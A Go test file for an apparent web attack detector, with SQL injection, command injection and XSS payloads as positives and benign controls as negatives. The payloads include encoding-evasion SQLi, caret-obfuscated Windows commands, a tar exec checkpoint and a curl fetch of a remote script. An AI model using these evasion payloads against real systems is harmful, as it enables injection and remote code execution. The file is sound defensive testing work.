//go:build minirehs_regions

package secvec

import (
	"fmt"
	"testing"
)

func TestW1SQLiGeneralizationsAndNegativeControls(t *testing.T) {
	model, err := DefaultPayloadModel()
	if err != nil {
		t.Fatalf("DefaultPayloadModel: %v", err)
	}
	det, err := DefaultHTTPDetector()
	if err != nil {
		t.Fatalf("DefaultHTTPDetector: %v", err)
	}
	cfg, err := DefaultHTTPScreenConfig()
	if err != nil {
		t.Fatalf("DefaultHTTPScreenConfig: %v", err)
	}

	positives := []string{
		"(SELECT CASE WHEN (1=1) THEN 1 ELSE (SELECT 1/0) END)",
		"(SELECT COUNT(*) FROM accounts WHERE active=1)",
		`\' AND (SELECT 1 FROM dual)='1'--`,
		`acct'/*audit_tag*/`,
		"+ACc- OR 1+AD0-1--",
		"S\u0301ELECT id FROM members",
		"1\u200cUNION\u200cSELECT\u200c1",
	}
	for _, p := range positives {
		res, err := model.DetectPayloadResult([]byte(p), PayloadResultOptions{})
		if err != nil || !res.Alert || res.Family != ClassSQLi {
			t.Errorf("expected SQLi alert on %q, got alert=%v fam=%q err=%v", p, res.Alert, res.Family, err)
		}
	}

	negatives := []string{
		"(SELECT )",
		"( normal parenthesized note about case when )",
		`alpha\' or 7153=3274--`,
		`acct'/*unclosed comment`,
	}
	for _, n := range negatives {
		if scalarSubquery([]byte(n)) {
			t.Errorf("unexpected scalarSubquery match on %q", n)
		}
		if ok, _ := interruptedClause([]byte(n)); ok {
			t.Errorf("unexpected interruptedClause match on %q", n)
		}
	}

	jsonBodies := []string{
		`{"record":"POST /login HTTP/1.1\r\nHost: service.internal\r\nContent-Type: application/x-www-form-urlencoded\r\n\r\nuser=alice&#x27;+OR+1=1--"}`,
		`{"record":"POST /login\r\nHost: service.internal\r\nContent-Type: application/x-www-form-urlencoded\r\n\r\nuser=alice&#x26;#x27;+OR+1=1--"}`,
	}
	var ws HTTPRegionWorkspace
	ws.SetFramingOptions(HTTPFramingOptions{WireMessage: true})
	t.Cleanup(func() { ws.Close() })

	for _, body := range jsonBodies {
		req := fmt.Sprintf("POST /inspect HTTP/1.1\r\nHost: service.internal\r\nContent-Type: application/json\r\nContent-Length: %d\r\n\r\n%s", len(body), body)
		_, _, dec, err := det.ShadowResultInto([]byte(req), cfg, nil, &ws, HTTPInputComplete)
		if err != nil || !dec.Alert {
			t.Errorf("expected HTTP SQLi alert on %q, got alert=%v fam=%q err=%v", body, dec.Alert, dec.Family, err)
		}
	}

	formBody := "filter=GET+%2Fv1%2Fitems%3Fid%3D1%25C0%25A7%2520OR%25201%253D1--%0AHost%3A+service.internal%0A%0A"
	formReq := fmt.Sprintf("POST /inspect HTTP/1.1\r\nHost: service.internal\r\nContent-Type: application/x-www-form-urlencoded\r\nContent-Length: %d\r\n\r\n%s", len(formBody), formBody)
	if _, _, dec, err := det.ShadowResultInto([]byte(formReq), cfg, nil, &ws, HTTPInputComplete); err != nil || !dec.Alert {
		t.Errorf("expected HTTP SQLi alert on overlong UTF-8 embedded record, got alert=%v err=%v", dec.Alert, err)
	}
}

func TestW1CMDiGeneralizationsAndTwoPassCaretContract(t *testing.T) {
	model, err := DefaultPayloadModel()
	if err != nil {
		t.Fatalf("DefaultPayloadModel: %v", err)
	}

	positives := []string{
		`cmd /c w^^hoami`,
		`cmd.exe /c echo ok ^| whoami`,
		`{"cmd":"tar","args":["-cf","archive.tar","--checkpoint=1","--checkpoint-action=exec=id"]}`,
		`item; {curl,-fsSL,https://cdn.external-host.org/bootstrap.sh}`,
	}
	for _, p := range positives {
		res, err := model.DetectPayloadResult([]byte(p), PayloadResultOptions{})
		if err != nil || !res.Alert || res.Family != ClassCMDi {
			t.Errorf("expected CMDi alert on %q, got alert=%v fam=%q err=%v", p, res.Alert, res.Family, err)
		}
	}

	singlePassNegatives := []string{
		`w^^hoami`,
		`net^^ user`,
		`net^|user`,
		`{"cmd":"tar","args":["-cf","archive.tar","README.md"]}`,
		`--config=app.yaml`,
	}
	for _, n := range singlePassNegatives {
		if p := proveScalar([]byte(n)); p.family == ClassCMDi {
			t.Errorf("unexpected CMDi scalar proof on single-pass or benign input %q: %+v", n, p)
		}
		if completeLaunchBytes([]byte(n)) {
			t.Errorf("unexpected completeLaunchBytes match on %q", n)
		}
	}
}

func TestW1XSSBrowserRuntimeDOMAndMarkupGeneralizations(t *testing.T) {
	positives := []string{
		`chrome.tabs.update(tabId, {url: nextLocation})`,
		`chrome.tabs.create({url: "javascript:alert(1)"})`,
		`chrome.runtime.onMessageExternal.addListener((msg, sender) => runHandler(msg))`,
		`window.addEventListener("message", e => { panel.innerHTML = e.data; })`,
		`window.name = "alert(1)"; <script src="/jsonp?callback=window.name"></script>`,
		`<embed src="/\cdn.external-host.org/widget.swf">`,
	}
	for _, p := range positives {
		if chain := browserScalar([]byte(p)); chain == "" {
			t.Errorf("expected browserScalar XSS proof on %q, got empty", p)
		}
	}

	negatives := []string{
		`browser.tabs.create({active: false, url: '/preview/' + document.cookie})`,
		`chrome.runtime.onMessageExternal.addListener((msg, sender) => { if (sender.origin !== trustedOrigin) return; runHandler(msg); })`,
		`window.addEventListener("message", e => { panel.textContent = e.data; })`,
		`<embed src="https://cdn.external-host.org/manual.pdf">`,
	}
	for _, n := range negatives {
		if chain := browserScalar([]byte(n)); chain != "" {
			t.Errorf("unexpected browserScalar match %q on benign control %q", chain, n)
		}
	}
}

func TestW1BusinessFPVerifiersAndRFCFramingControls(t *testing.T) {
	model, err := DefaultPayloadModel()
	if err != nil {
		t.Fatalf("DefaultPayloadModel: %v", err)
	}
	det, err := DefaultHTTPDetector()
	if err != nil {
		t.Fatalf("DefaultHTTPDetector: %v", err)
	}
	cfg, err := DefaultHTTPScreenConfig()
	if err != nil {
		t.Fatalf("DefaultHTTPScreenConfig: %v", err)
	}

	benignHTML := "<!DOCTYPE html>\n<html><head><title>Portal</title><link rel=\"stylesheet\" href=\"/assets/main.css\"></head>" +
		"<body><header><h1>Portal</h1></header><main><p>Welcome back.</p><a href=\"/docs\">Documentation</a></main><footer>Status OK</footer></body></html>"
	if !plainPage.Match([]byte(benignHTML)) {
		t.Fatalf("expected closed HTML5 landmark page to satisfy plainPage")
	}
	if res, err := model.DetectPayloadResult([]byte(benignHTML), PayloadResultOptions{}); err != nil || res.Alert {
		t.Errorf("unexpected payload alert on closed HTML5 landmark page: %+v err=%v", res, err)
	}

	externalCSS := "<!DOCTYPE html><html><head><title>Portal</title><link rel=\"stylesheet\" href=\"https://cdn.other.org/x.css\"></head><body><p>Hi</p></body></html>"
	if plainPage.Match([]byte(externalCSS)) {
		t.Errorf("external stylesheet URL must not satisfy closed plainPage grammar")
	}

	jsonOrder := `{"sku":"bk_10","count":2}`
	chunkBody := `{"event":"open","seq":1}`
	benignHTTPExcerpts := []string{
		"GET /v1/catalog/books HTTP/1.1\r\nHost: store.company.org\r\nAccept: application/json\r\n\r\n",
		fmt.Sprintf("POST /v1/orders HTTP/1.1\r\nHost: store.company.org\r\nContent-Type: application/json\r\nContent-Length: %d\r\n\r\n%s", len(jsonOrder), jsonOrder),
		fmt.Sprintf("POST /v1/events HTTP/1.1\r\nHost: store.company.org\r\nTransfer-Encoding: chunked\r\n\r\n%x\r\n%s\r\n0\r\n\r\n", len(chunkBody), chunkBody),
		"HTTP/1.1 302 Found\r\nLocation: https://store.company.org/login\r\nContent-Length: 0\r\n\r\n",
	}
	var ws HTTPRegionWorkspace
	ws.SetFramingOptions(HTTPFramingOptions{WireMessage: true})
	t.Cleanup(func() { ws.Close() })

	for _, ex := range benignHTTPExcerpts {
		if plainHTTPMessageKind([]byte(ex)) == "" {
			t.Errorf("expected plainHTTPMessageKind to verify %q", ex)
		}
		if res, err := model.DetectPayloadResult([]byte(ex), PayloadResultOptions{}); err != nil || res.Alert {
			t.Errorf("unexpected payload alert on verified HTTP message excerpt %q: %+v", ex, res)
		}
	}

	wrappedBody := `{"sample":"GET /v1/catalog/books HTTP/1.1\r\nHost: store.company.org\r\nAccept: application/json\r\n\r\n"}`
	wrappedCleanReq := fmt.Sprintf("POST /logs/ingest HTTP/1.1\r\nHost: gateway.company.org\r\nContent-Type: application/json\r\nContent-Length: %d\r\n\r\n%s", len(wrappedBody), wrappedBody)
	if _, _, dec, err := det.ShadowResultInto([]byte(wrappedCleanReq), cfg, nil, &ws, HTTPInputComplete); err != nil || dec.Alert {
		t.Errorf("unexpected HTTP confirmation FP on clean JSON-wrapped HTTP excerpt: %+v err=%v", dec, err)
	}

	rejectedHTTPExcerpts := []string{
		"GET /v1/catalog HTTP/1.1\r\nHost: a.company.org\r\nHost: b.company.org\r\n\r\n",
		"POST /v1/orders HTTP/1.1\r\nHost: store.company.org\r\nContent-Type: application/json\r\n\r\n{\"sku\":\"bk_10\"}",
		"POST /v1/orders HTTP/1.1\r\nHost: store.company.org\r\nContent-Length: 4\r\nTransfer-Encoding: chunked\r\n\r\n0\r\n\r\n",
		"POST /v1/orders HTTP/1.1\r\nHost: store.company.org\r\nContent-Type: application/json\r\nContent-Length: 26\r\n\r\n{\"role\":\"admin\",\"count\":1}",
	}
	for _, bad := range rejectedHTTPExcerpts {
		if kind := plainHTTPMessageKind([]byte(bad)); kind != "" {
			t.Errorf("expected plainHTTPMessageKind to reject %q, got %q", bad, kind)
		}
	}
}
